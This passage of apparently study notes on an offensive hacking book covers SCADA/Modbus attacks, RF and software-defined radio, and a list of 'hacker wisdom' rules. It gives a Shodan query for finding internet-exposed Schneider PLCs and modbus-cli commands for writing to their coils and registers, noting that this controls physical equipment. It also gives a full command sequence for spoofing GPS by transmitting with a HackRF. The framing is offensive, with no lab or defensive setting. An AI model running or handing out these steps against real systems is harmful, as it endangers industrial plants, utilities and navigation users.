| **No checksum** (TCP) | Attacker can spoof packets |
| **No broadcast suppression** | Flood of messages = DoS |

---

## Finding SCADA with Shodan

```
Search on shodan.io: TM221
```

Returns IP addresses of Schneider Electric TM221 PLCs exposed to the internet.  
Many are vulnerable and unpatched.

---

## Hacking Modbus with modbus-cli

```bash
# Install
gem install modbus-cli

# Help
modbus --help
```

### Address Terminology (Schneider Electric)

| Schneider Notation | Modicon Notation | Type |
|-------------------|-----------------|------|
| `%MW100` | `400101` | Holding Register |
| `%M0` | `101` | Coil (Boolean ON/OFF) |

### Reading Values

```bash
# Read 10 holding registers starting at %MW100
modbus read <IP> %MW100 10

# Read 10 coils (Boolean values) starting at 101
modbus read <IP> 101 10

# Save 100 values to file
modbus read --output scadaoutput.txt <IP> %MW100 100
```

### Writing Values

```bash
# Turn on 10 coils (set all to 1)
modbus write <IP> %MW100 1 1 1 1 1 1 1 1 1 1

# Verify
modbus read <IP> %MW100 10
```

> 🎯 **Impact:** Writing to coils/registers can physically control industrial equipment — valves, motors, breakers, actuators.

---

## Real-World Context

> OTW notes this tool was used during the **Ukraine/Russia war** to disrupt Russian industrial systems.

SCADA/ICS hacking in cyber warfare can:
- Disable power grids
- Disrupt water treatment
- Sabotage manufacturing
- Create physical destruction (cf. Stuxnet against Iranian centrifuges)

---

## ⚡ Key Commands Summary

```bash
gem install modbus-cli                              # Install
modbus read <IP> %MW100 10                         # Read 10 registers
modbus read <IP> 101 10                            # Read 10 coils
modbus write <IP> %MW100 1 1 1 1 1 1 1 1 1 1      # Write to registers
modbus read --output out.txt <IP> %MW100 100       # Save to file
```

---



---

# Chapter 15 — Radio Frequency (RF) Networks & SDR


---

## Why RF for Hackers?

RF signals are **everywhere** and largely **unsecured**:
- Car key fobs, garage doors, wireless switches
- Aircraft communication (ATC)
- Aircraft position (ADS-B)
- Pager messages (often unencrypted)
- Cellular (2G/3G/4G)
- Police and military comms
- Satellite signals
- SCADA remote terminal units
- GPS signals

Many have **little or no security**. Those that do are often vulnerable to **replay attacks** (no timestamps/randomization).

---

## Basic Radio Terminology

| Term | Definition |
|------|-----------|
| **Amplitude** | Strength of the radio signal |
| **Frequency (Hz)** | Cycles per second of radio waves |
| **Sample Rate** | Rate at which analog data is captured digitally (Hz) |
| **Filter** | Removes noise and interference from signals |
| **DSP** | Digital Signal Processing — analyze/modify signals via software |

---

## Radio Attack Methods

| Method | Description |
|--------|-------------|
| **Sniffing** | Passively capture and study RF traffic |
| **Replay** | Record and retransmit a signal (no timestamps → works on many systems) |
| **Signal Deception** | Spoof a valid signal (need to know packet structure + keys) |
| **Signal Hijacking** | Pull target onto fake network (femtocell, Stingray) |
| **DoS** | Jam or flood signals to block communication |

---

## SDR Hardware Comparison

| Hardware | Price | Tx/Rx | Frequency | Best For |
|----------|-------|-------|-----------|---------|
| **RTL-SDR** | ~$35 | Rx only | 500kHz–1.75GHz | Beginners, listening only |
| **HackRF One** | ~$300 | Half-duplex | 1MHz–6GHz | Replay attacks, beginner Tx |
| **BladeRF** | ~$400 | Full-duplex | to 3.8GHz | High-performance |
| **LimeSDR** | ~$300 | Full-duplex | varies | Apps-enabled, broadest support |
| **USRP** | $500+ | Full-duplex | varies | Research & development |

> **Recommendation:**  
> Starting out → **RTL-SDR** (~$35, receive-only)  
> Need to transmit (replay attacks) → **HackRF One**  
> High-performance / full-duplex → **BladeRF or LimeSDR**

---

## Setting Up RTL-SDR + HDSDR (Windows)

```
1. Download Zadig from http://zadig.akeo.ie/
2. Install WinUSB driver for RTL device ("Bulk-In, Interface 0")
3. Download HDSDR from http://hdsdr.de/download/HDSDR_install.exe
4. Download ExtIO_RTL2832.DLL → copy to HDSDR install dir
5. Launch HDSDR → select ExtIO_RTL2832.DLL
```

### Sampling Rate
Set via Bandwidth button. For FM radio, ≥48 kHz is sufficient (human ear can't distinguish higher).

### Listen to FM Radio
1. Click FM mode icon
2. Set Frequency to your local FM station (e.g. 101.5 MHz)
3. Adjust volume slider

---

## Intercept Aircraft Communications

Aircraft voice comms use **AM radio** (not FM — AM travels farther):

| Band | Frequency | Use |
|------|-----------|-----|
| HF | 3–30 MHz | Long-range, intercontinental (bounces off ionosphere) |
| VHF | 118–137 MHz | Line-of-sight, high quality (local airport) |

```
1. Open HDSDR
2. Set Mode to "AM", Frequency Manager to "Air"
3. Set sampling rate ≥ 40 kHz (2x max human voice frequency)
4. Google your local airport → find ATC frequencies
   (e.g. Tower: 118.9, Ground: 121.7)
5. Navigate to that frequency → red spike = activity → listen!
```

---

## Track Aircraft Position — ADS-B with dump1090

Every aircraft broadcasts an **ADS-B signal** every second containing:
- GPS location
- Altitude
- Ground speed
- Aircraft ID

```bash
# Install dump1090
sudo git clone https://github.com/antirez/dump1090

# Or use DragonOS (Linux distro designed for SDR)
# https://sourceforge.net/projects/dragonos-focal/

# Navigate to directory
cd dump1090

# Run (raw output)
./dump1090

# Raw data
./dump1090 --raw

# Interactive table (updates per second)
./dump1090 --interactive

# Map overlay in browser (like FlightRadar24 for your area)
./dump1090 --interactive --net
# then open: http://localhost:8080
```

---

## GPS Spoofing — Hide Your Location

You can spoof your GPS position using **HackRF One** (must be able to transmit).

```bash
# Step 1: Create directory and download GPS spoof software
mkdir GPS_SPOOF && cd GPS_SPOOF
sudo git clone https://github.com/osqzss/gps-sdr-sim.git
cd gps-sdr-sim

# Step 2: Compile (with motion support so spoof appears moving, not static)
sudo gcc gpssim.c -lm -O3 -o gps-sdr-sim -DUSER_MOTION_SIZE=4000

# Step 3: Download today's GPS satellite ephemeris file (requires free registration)
# https://cddis.nasa.gov/archive/gnss/data/daily/YEAR/brdc/

# Step 4: Find GPS coordinates of target location (Google Maps)
# Example: The Kremlin, Moscow = 55.75911, 37.61640

# Step 5: Generate spoofed GPS signal file
sudo ./gps-sdr-sim -b 8 -e brdc0010.22n -l 55.75911,37.61640,100

# Step 6: Transmit with HackRF (GPS frequency = 1575.42 MHz)
sudo hackrf_transfer -t gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 0

# Result: Anyone tracking your GPS signal sees you in the Kremlin!
```

---

## Real-World RF Attack Scenarios

| Target | Attack | Tool |
|--------|--------|------|
| Car key fob | SARA relay attack | RF transceivers |
| Garage door | Replay attack | HackRF + GNU Radio |
| Aircraft ATC | Passive interception | RTL-SDR + HDSDR |
| Aircraft position | ADS-B monitoring | RTL-SDR + dump1090 |
| GPS tracking | GPS spoofing | HackRF + gps-sdr-sim |
| Pager messages | Sniff unencrypted data | RTL-SDR + multimon-ng |
| SCADA RTUs | Intercept radio control | SDR + protocol analysis |

---

## ⚡ Exercises

1. Install the HDSDR software.
2. Listen to your local airport ATC communications.
3. Use RTL-SDR + dump1090 to capture aircraft location and speed data in your area.

---



---

# Appendix A — Cyberwarrior Wisdom of Master OTW


---

> *"Hacking is the new martial art of the 21st century. To become a master hacker, you must think strategically and analytically."* — OTW

---

## The 23 Rules

| # | Wisdom |
|---|--------|
| 1 | Fools talk. The wise listen. |
| 2 | Hacking is a process, not a technology or collection of tools. |
| 3 | Hacking is the ultimate martial art. |
| 4 | If a service is free, you are not the customer; you are the product. |
| 5 | Only the fool goes to battle without adequate reconnaissance of their enemy. |
| 6 | "Listen" closely and intently to your enemy; they will tell you everything you need to know to defeat them. |
| 7 | If you believe in nothing, you can be led to believe anything. |
| 8 | Every adversary — no matter how strong and powerful — always has a weakness. Find the weakness and exploit it. |
| 9 | A great offense might win the battle, but an impregnable defense wins the war. |
| 10 | Turn the power and strength of your opponent against them. |
| 11 | The battle often goes NOT to the strongest but to the most persistent. |
| 12 | There is ALWAYS opportunity in chaos. |
| 13 | Avoid your adversary's strengths and attack their weaknesses. |
| 14 | Never become predictable. |
| 15 | When faced with an adversary of overwhelming power and strength, do not face them head-on. Strike only when you have the element of surprise. |
| 16 | Understanding human psychology, motivation, and behavior is one of the hacker's most important tools. |
| 17 | A series of persistent, small wins will defeat your opponent. |
| 18 | Create confusion and dissension within the ranks of your opponent. |
| 19 | At times, it can be advantageous to retreat to lure your opponent into a vulnerable and indefensible position. |
| 20 | People on social media are much less than they appear. |
| 21 | In cyber war, industrial facilities can be both a target and a weapon. |
| 22 | To remain safe and anonymous on the Internet, you must have a thorough and deep understanding of digital forensics. |
| 23 | Humility makes you stronger; hubris makes you vulnerable. |

---

## Key Themes

**On Reconnaissance:** Rules 5, 6 — never attack blind. Recon first, always.

**On Persistence:** Rules 11, 17 — skill matters less than determination and consistency.

**On Deception:** Rules 14, 15, 18, 19 — unpredictability and misdirection are weapons.

**On Psychology:** Rules 7, 16, 20 — humans are the weakest link. Understand them.

**On Defense:** Rules 9, 22 — offense is flashy, but defense wins long-term.

**On Ego:** Rules 4, 23 — stay humble, stay skeptical.

---

